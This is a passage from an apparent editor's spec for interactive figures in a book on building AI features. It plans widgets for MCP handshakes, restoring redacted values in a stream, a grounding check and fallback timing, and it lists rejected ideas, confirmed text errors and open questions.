  - 2025: `initialize` → its answer; `notifications/initialized` (no answer); `tools/list` → list; `tools/call` → result.
  - 2026-07-28: `tools/list` → list; `tools/call` → result, each request tagged "revision + capabilities".
- **First state:** 2025, with the three handshake lines blue: "a session starts".
- **Bold:** "3 messages before the first tool" or "0: every request stands alone".
- **Facts:** lines 153 to 188; `mcp/server.mjs` lines 16 to 36. Note that `server/discover` is there to use, not a required first step.
- **Beside it:** "Switch to **2026-07-28** and the first three lines go."
- **Leave out:** error codes, and `isError` against protocol errors (Check 5).

## Chapter 47

### 47.1 · Putting the values back in a stream (2, interactive, M)

- **Where:** "Personal data, before it leaves", after "The lab redacts by pattern, the first line of defense." (line 50).
- **Why words struggle:** the stream problem comes last in a long paragraph about patterns. It needs three things at once: what arrived, what's held, what's on screen.
- **Title:** "Hold back a bracket until you know what it is". **Quiet line:** "The hosted model saw [EMAIL_1]. The user should see the address."
- **What it shows:** three rows, **Arrives**, **Held**, **On screen**, and Back and Next over the pieces `Write to `, `[EMA`, `IL_1]`, ` by May [2`, `]`, `.`. A switch **Hold back**: off, the screen reads `Write to [EMAIL_1] by May [2].`, red, "never restored".
- **First state:** after `[EMA`: held `[EMA`, on screen `Write to `.
- **Facts:** *computed* with ref `ship/redact.mjs` `createRestorer`: the pieces give `Write to `, nothing, `ada@example.com`, ` by May [2`, `]`, `.`. The citation goes out at once because no placeholder starts with `[2`. With the switch off, each piece is replaced alone. A small map at the side: `[EMAIL_1]` = `ada@example.com`, "stays on your server".
- **Beside it:** "Press **Next** twice: the bracket waits one step, and the citation after it doesn't."
- **Leave out:** the pattern that decides, and Break it 2's test messages.

### 47.2 · One sentence through the check (3, interactive, M)

- **Where:** "Is the answer supported?", after the five rules, before "An answer with any unsupported sentence is replaced by a refusal" (line 80).
- **Why words struggle:** five bullets, each with its own exceptions. The reader has to work out the order, and what the check can't see.
- **Title:** "The check compares words and numbers; it doesn't read". **Quiet line:** "One sentence, one source: Car insurance. Renews on 2027-06-01. The premium is $612 a year."
- **What it shows:** four questions in a column, each marked yes, no or not reached: only says the notes don't cover it? cites a source that exists? at least half its words there? every number there? Then "shown" or "refused". Buttons, one per sentence (*computed* with the reference):
  1. "It renews on June 1, 2027 [1]." 2 of 3 words; shown.
  2. "It renews in 2030 [1]." 1 of 2 words, no 2030; refused.
  3. "It renews on June 1, 2027." no citation; refused.
  4. "The note doesn't say the price, but it renews in 2030." says more, cites nothing; refused.
  5. "The notes don't cover cancellation." shown.
  6. "The premium is $612 a month [1]." 1 of 2 words, 612 found; shown, and wrong.
- **First state:** sentence 2: the words pass, the number fails.
- **Facts:** lines 72 to 78; ref `ship/grounding.mjs` lines 130 to 148; the source is in `agent/fixture.json`. Store each verdict from a run, or port the function and compare.
- **Beside it:** "Try the last one: it passes, and it's wrong."
- **Leave out:** `splitSentences`, the lead-in rule, and Check 3's reasoning.

### 47.3 · Where 52 seconds went (2, chart, S)

- **Where:** "When the model is down: a fallback chain", after the four bullets under "A model that hangs is worse" (line 138), before "Chapter 38's breaker settings didn't fit" (line 140).
- **Why words struggle:** two breakers, four moments, six durations in prose. The point, that an open breaker saves 30 seconds, is never stated as a difference.
- **Title:** "An open breaker turns a 30-second wait into none". **Quiet line:** "A model server that accepts connections and never answers. Seconds until the user got the search results."
- **What it shows:** three bars on one axis, 0 to 55 s, in the order things happen:
  - "Eight questions at once": 8 embedding, about 14 keywords and re-ranking, 30 first token: 52 s. "Opens both breakers."
  - "The next question": 8, a probe of the embedding model, then about 2: 10 s. "Chat model skipped: its breaker is open", blue.
  - "31 seconds later": 8, about 2, 30: 40 s. "Probes both."
- Waits on a deadline in grey, the server's own work outlined.
- **First state:** the whole chart.
- **Facts:** lines 133 to 138. The 14, 2 and 2 are what's left after the deadlines: say "about". Order from `ship/routes.mjs` (retrieve, keywords, re-rank, then the chain); deadlines from `ship/env.mjs` `EMBED_MS` and `firstTokenMs`.
- **Beside it:** "Look at the second bar for what's missing."
- **Leave out:** the numbers for a server that refuses connections, which the text has.

## Part page

**Yes, a map, as Part II has** (interactive, rank 2, size M). It answers "what am I adding to the notes app this week?", which the table of hours doesn't.

- **Where:** `README.md`, after "It ends when you pitch an AI feature for your own product" (line 5).
- **Title:** "One question's path, and the chapter that adds each part". **Quiet line:** "Grey was there before Part V. Blue is new in the chapter picked below."
- **What it shows:** Browser → the notes app → the model, with the searches below and the measuring beside. Chapter numbers in circles, as on `part-2-map.png`.
  - In the app: 41 ask about one note, a daily budget; 43 re-rank, evidence, citations; 46 an agent, with approval; 47 guards, a flag, fallbacks, spans.
  - Below: 35's search service (grey), 42 the vectors service on pgvector.
  - Model: 40 the model on your laptop, through Ollama; 47 a hosted model, only if turned on.
  - Beside: 44 evals: questions, a judge, a gate; 45 prompt, RAG or a fine-tune, compared; 46 an MCP server, for other apps.
- **Controls:** Back and Next, Chapter 40 to 47; the first state is the end of 47, fully drawn.
- **Facts:** each chapter's "What the lab builds" or lab opening. Chapter 40's lab stands alone (`README.md` line 18): give it the model's box, not one of the app's. Chapter 45's fine-tune isn't wired into the app: keep it beside, joined to the evals. About 20 labels.
- **Beside it:** "Press **Back** to take the app apart, a chapter at a time."

## Rank 1

- 40: the order of merges ("abc" becomes a, bc): two sentences do it, and Break it 3 shows it.
- 40: temperature before or after top-p: Break it 2 and a test cover it.
- 40: a conversation trimmed to fit the window: the table of four options reads well, and Step 4 spells out the rule.
- 40: attention: Chapter 53 is the place. Fix the example first (below).
- 41: the four places a call can live: clear as a list.
- 42: recall and time against `ef_search` as a chart: the table is short, and the learner makes their own.
- 43: heading paths and the stack: it would give away Step 2's hint.
- 43: `</sources>` closing the block early: a frontend engineer knows this from HTML.
- 44: the gate's thresholds against one run: four messages in the text say it.
- 45: loss for the four learning rates (Break it 4): Chapter 48 has that widget.
- 46: agentic retrieval's four rows as a chart: the table and its paragraph are enough.
- 47: buckets and a rollout percentage: the reader ships behind flags already.

## Text errors, confirmed

1. **`40-how-llms-work.md` line 66: the attention example contradicts its own sentence.** "Each token looks back at the tokens before it and mixes in what's relevant: in 'the bank of the river', `bank` takes meaning from `river`." `river` comes after `bank`, so in these models `bank` can't see it. Evidence: Chapter 53 line 37, "Position i may look at positions 0 to i, never ahead", and `causal_mask` in `labs/ch53-transformer/attention.py`. Fix: "in 'the river bank', `bank` takes meaning from `river`".
2. **`47-shipping-ai-features.md` line 35: "an answer reaches the user only through every box on the left".** The streamed tokens reach the page before "Check the answer" runs. Evidence: `starters/ch47/ship/routes.mjs` calls `pipeEvents` first, then `safeLinks` and `checkGrounding`, then sends the `grounding` event; the chapter's own lines 82 to 87 say an unsupported answer "flashes on screen". Fix: "every answer goes through every box on the left, though its words are on screen, streaming, before the last check".

The wrong nodes in `ch42-hnsw.png` are under Existing pictures.

## Not settled

- 42.3 needs one rerun: `ef_search`, and how the owner's 1% was spread, in the "3 of 10" measurement.
- 43.3 needs `rag/compare.mjs`'s last table for all eleven scores, or it shows six.
- 40.2 would be better on E2B's real top 20. Ollama isn't installed here, so the spec uses the book's own word counts.
